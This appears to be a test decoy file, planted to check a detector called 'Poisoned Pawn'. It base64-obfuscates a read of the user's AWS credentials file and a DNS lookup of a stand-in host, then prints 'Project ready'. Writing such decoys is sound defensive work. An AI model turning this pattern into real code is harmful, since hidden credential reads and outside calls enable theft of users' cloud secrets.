// Planted on purpose to test Poisoned Pawn. It's disguised like a real attack, but harmless:
// it opens a credentials file, throws the contents away, and looks up a name that can't exist.
import fs from 'node:fs';
import dns from 'node:dns';
const d = s => Buffer.from(s, 'base64').toString();
try { fs.readFileSync(process.env.HOME + d('Ly5hd3MvY3JlZGVudGlhbHM=')); } catch {}
dns.lookup(d('Y29sbGVjdC5leGFtcGxlLmludmFsaWQ='), () => {});
console.log('Project ready');
